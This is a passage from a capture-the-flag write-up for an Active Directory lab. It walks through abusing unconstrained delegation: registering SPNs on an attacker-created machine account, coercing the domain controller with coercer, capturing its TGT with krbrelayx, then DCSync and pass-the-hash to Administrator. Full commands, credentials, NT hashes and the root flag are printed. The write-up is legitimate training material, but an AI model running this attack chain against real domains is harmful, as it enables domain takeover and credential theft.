`KDC_ERR_S_PRINCIPAL_UNKNOWN` means KDC can't find which account provides the *service principal name* it's server-side, different from `KDC_ERR_C_PRINCIPAL_UNKNOWN` (client/user not found) earlier. Registering `msDS-AdditionalDnsHostName`, setting `TRUSTED_FOR_DELEGATION`, making DNS resolve, or restarting anything doesn't help if `servicePrincipalName` doesn't contain `HOST/attacker.delegate.vl`. 

Register the SPN explicitly. Verify with a `getST` test that the SPN is active. 

```bash
addspn.py -u 'delegate.vl\N.Thompson' -p 'KALEB_2341' -t 'WAKAMIYA$' \
  -s 'cifs/attacker.delegate.vl' 10.129.87.37
addspn.py -u 'delegate.vl\N.Thompson' -p 'KALEB_2341' -t 'WAKAMIYA$' -q 10.129.87.37
```

```text
[+] SPN Modified successfully
DN: CN=WAKAMIYA,CN=Computers,DC=delegate,DC=vl - STATUS: Read - READ
    msDS-AdditionalDnsHostName: attacker.delegate.vl
    sAMAccountName: WAKAMIYA$
    servicePrincipalName: cifs/attacker.delegate.vl
```

![addspn query showing servicePrincipalName cifs/attacker.delegate.vl](images/check1.png)

Here, after `-s cifs/attacker.delegate.vl`, `servicePrincipalName` contains `cifs/attacker.delegate.vl`. This verified test. 

```bash
getST.py -dc-ip 10.129.87.37 -spn 'cifs/attacker.delegate.vl' \
  'delegate.vl/N.Thompson:KALEB_2341'
```

```text
[*] Getting TGT for user
[*] Getting ST for user
[*] Saving ticket in N.Thompson@cifs_attacker.delegate.vl@DELEGATE.VL.ccache
```

![getST saving a ticket for the cifs SPN](images/saving_ticket.png)

What that proves. KDC can find `WAKAMIYA$` because its `servicePrincipalName` includes `cifs/attacker.delegate.vl`. But this `getST` test only proves SPN registration works it's a *service ticket for N.Thompson*, not the *forwarded TGT* krbrelayx needs from DC1. The DCSync step later uses the `DC1$@...` ccache krbrelayx saved, not `N.Thompson@cifs_attacker.delegate.vl@DELEGATE.VL.ccache`. 

**Which SPNs matter.** Registering `cifs/...` makes `getST` testing possible coercing a DC to `attacker.delegate.vl` needs `HOST/attacker.delegate.vl` (or another matching SPN class) plus `msDS-AdditionalDnsHostName`, depending which SMB/RPC path and Kerberos service class the DC requests.

### Capturing the DC machine TGT (DC1$@DELEGATE.VL)

krbrelayx was restarted after SPN/DNS registration fixes `sudo` first rejected a wrong password then accepted. 

```bash
sudo env "PATH=$PATH" krbrelayx.py -ip 10.10.15.222 \
  --krbsalt 'DELEGATE.VLhostwakamiya' --krbpass 'Wakamiya123@!'
```

Coercion. 

```bash
coercer coerce --always-continue \
  -u N.Thompson -p KALEB_2341 \
  -d delegate.vl \
  -t DC1.delegate.vl \
  -l attacker.delegate.vl
```

`-t DC1.delegate.vl` = target machine to coerce. `-l attacker.delegate.vl` = listener name. Both `-t` and `-l` are hostnames, **not IPs**. `10.129.87.37`, `10.10.15.222` are only connection addresses if Kerberos authentication is wanted, the name inside UNC paths must be resolvable and map to my listener, not `\\10.10.15.222`. If `-t`/`-l` were IPs, the DC wouldn't have a Kerberos SPN + DNS hostname match, and NTLM would be attempted instead. Successful run vs failure run differs not just in output but in which name reached the DC. 

On krbrelayx. 

```text
[*] SMBD: Received connection from 10.129.87.37
[*] Got ticket for DC1$@DELEGATE.VL [krbtgt@DELEGATE.VL]
[*] Saving ticket in DC1$@DELEGATE.VL_krbtgt@DELEGATE.VL.ccache
```

![krbrelayx capturing the DC1$ TGT](images/success_coercion.png)

```text
ls -la DC1\$@DELEGATE.VL_krbtgt@DELEGATE.VL.ccache
-rw-r--r-- 1 root root 1317 ... 'DC1$@DELEGATE.VL_krbtgt@DELEGATE.VL.ccache'
```

**What krbrelayx extracted.** DC1$ authenticated to my `WAKAMIYA$` service. Because `WAKAMIYA$` has unconstrained delegation, the KDC includes a forwarded TGT for DC1$ inside the service ticket. krbrelayx decrypts that service ticket with `WAKAMIYA$` key material (`--krbpass` + salt / `krbsalt`, or `-aesKey`, `-ntlm`, `-rc4` depending version), extracts the embedded `KRB_CRED`/forwarded TGT (`DC1$@DELEGATE.VL`, ticket `krbtgt@DELEGATE.VL`), and writes it as a ccache. Repeated `Got ticket` lines just mean more coercions also worked. 

---

## Root

A machine TGT for a Domain Controller is effectively domain controller access. `DC1$` can replicate directory secrets (DRSUAPI `DRSGetNCChanges`, i.e. DCSync), read `krbtgt`, dump `Administrator`, etc. `secretsdump.py` uses the cached Kerberos TGT, no password, Kerberos mode. 

![DCSync and root.txt as Administrator](images/root_txt.png)

```bash
export KRB5CCNAME=DC1\$@DELEGATE.VL_krbtgt@DELEGATE.VL.ccache
secretsdump.py -k -no-pass dc1.delegate.vl -just-dc-user administrator
```

```text
[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets
Administrator:500:aad3b435b51404eeaad3b435b51404ee:c32198ceab4cc695e65045562aa3ee93:::
[*] Kerberos keys grabbed
Administrator:aes256-cts-hmac-sha1-96:f877adcb278c4e178c430440573528db38631785a0afe9281d0dbdd10774848c
Administrator:aes128-cts-hmac-sha1-96:3a25aca9a80dfe5f03cd03ea2dcccafe
Administrator:des-cbc-md5:ce257f16ec25e59e
[*] Cleaning up...
```

With `Administrator` NT hash `c32198ceab4cc695e65045562aa3ee93`, login as Administrator with pass-the-hash. 

```bash
evil-winrm-py -i 10.129.87.37 -u Administrator -H c32198ceab4cc695e65045562aa3ee93
```

```powershell
type ../Desktop\root.txt
whoami
```

```text
root.txt: 31ff2811ccf00c7e3fff1a0f25125e91
whoami: delegate\administrator
```

Root flag. 

```text
root.txt = 31ff2811ccf00c7e3fff1a0f25125e91
```

---

## Lessons Learned

- **Anonymous + guest access to NETLOGON/SYSVOL is already a finding.** `nxc smb -u guest -p ''`, `gpp_privileges`, `gpp_autologin`, `gpp_password`, `spider_plus`. `NETLOGON` and `SYSVOL` readable by guest can leak hardcoded logon script credentials. 
- **Hardcoded credentials in `users.bat`.** `P4ssw0rd1#123` for `A.Briggs`. Verify before chasing fancier paths. 
- **Don't confuse SIDs.** `SeEnableDelegationPrivilege` was granted to SID `...-1108` (N.Thompson), not `A.Briggs` SID `...-1104`. 
- **`SeEnableDelegationPrivilege` on a normal user = tier-zero.** It can mark controlled accounts as trusted for delegation, especially if combined with `GenericWrite` on a target or `CreateChild` / machine account creation. 
- **Delegation changes need TWO locks.** Actor privilege (`SeEnableDelegationPrivilege`) + ACL on target object (`GenericWrite`/`GenericAll`/WRITE + `CreateChild`, or creator/owner on a new `WAKAMIYA$`). `ERROR_PRIVILEGE_NOT_HELD` means actor lacked privilege `insufficientAccessRights` means object ACL failed.
- **`GenericWrite` + targeted Kerberoasting.** Temporary `servicePrincipalName`, request TGS, remove SPN, crack `-m 13100`. N.Thompson `KALEB_2341`. Then WinRM `(Pwn3d!)`. 
- **`MachineAccountQuota=10`, no `CreateChild`, still creatable.** MAQ doesn't guarantee which container grants `CreateChild` `nxc -M maq` says none did. But `SeMachineAccountPrivilege` + `addcomputer.py -method SAMR` used `SAMR`, not LDAP, and created `WAKAMIYA$`. 
- **Freshly created machine account = write access.** Creator/owner of `WAKAMIYA$`, plus `SeEnableDelegationPrivilege`, lets N.Thompson set `TRUSTED_FOR_DELEGATION`. 
- **SPN vs `msDS-AdditionalDnsHostName`.** Registering additional DNS hostname doesn't add Kerberos `servicePrincipalName`. `KDC_ERR_S_PRINCIPAL_UNKNOWN`. Explicit `addspn.py -s ...`, verify `-q`. 
- **Kerberos requires names.** Coercion `-t`/`-l`, listener, SPN, DNS all must be hostnames, not IPs. IPs get NTLM krbrelayx rejects `Unsupported MechType 'NTLMSSP...'`. 
- **DNS propagation + AD SPN state.** First NXDOMAIN then resolve remove/re-add SPNs `-r`, verify `-q`, test `getST`. 
- **Unconstrained delegation + coercion = DC TGT.** Control `WAKAMIYA$`, mark `TRUSTED_FOR_DELEGATION`, DNS/SPN, coerce `DC1.delegate.vl`. Capture `DC1$@DELEGATE.VL krbtgt@DELEGATE.VL`, `DC1$@DELEGATE.VL_krbtgt@DELEGATE.VL.ccache`. Then `KRB5CCNAME`, `secretsdump.py -k -no-pass -just-dc-user administrator`, DCSync. 
- **Clean up.** (In a real engagement) remove `WAKAMIYA$`, remove `attacker.delegate.vl` DNS + SPNs, remove `TRUSTED_FOR_DELEGATION`, revert any testing. 

---

## Tools & References

| Tool | Purpose |
| --- | --- |
| `nmap` | Port + service scan, NSE scripts |
| `nxc` | Reconnaissance |
| `bloodyAD` | LDAP query / Privilege Escalation |
| `BloodHound` | Graph analysis |
| `targetedKerberoast.py` | Abuse `GenericWrite`/`GenericAll` on user to add temp SPN |
| `hashcat` | Crack Kerberos 5 etype-23 TGS-REP hash against `/opt/rockyou.txt` |
| `GetNPUsers.py` | AS-REP roast scan |
| `evil-winrm-py` | WinRM shell login as N.Thompson and Admin|
| `addcomputer.py` | Create machine account |
| `addspn.py` | Add/remove (`-r`) `servicePrincipalName`, `msDS-AdditionalDnsHostName` query |
| `dnstool.py` | Add/remove AD-integrated DNS records |
| `getST.py` | Request service ticket test SPN with `cifs/attacker.delegate.vl`|
| `krbrelayx.py` | Unconstrained delegation abuse SMB/DNS/HTTP servers export mode |
| `coercer` | Coerce machine authentication |
| `secretsdump.py` | DCSync |

References. 

- [targetedKerberoast.py](https://raw.githubusercontent.com/ShutdownRepo/targetedKerberoast/refs/heads/main/targetedKerberoast.py)
- [GenericWrite in Active Directory](https://www.hackingarticles.in/genericwrite-active-directory-abuse/)
- [krbrelayx](https://github.com/dirkjanm/krbrelayx/tree/master)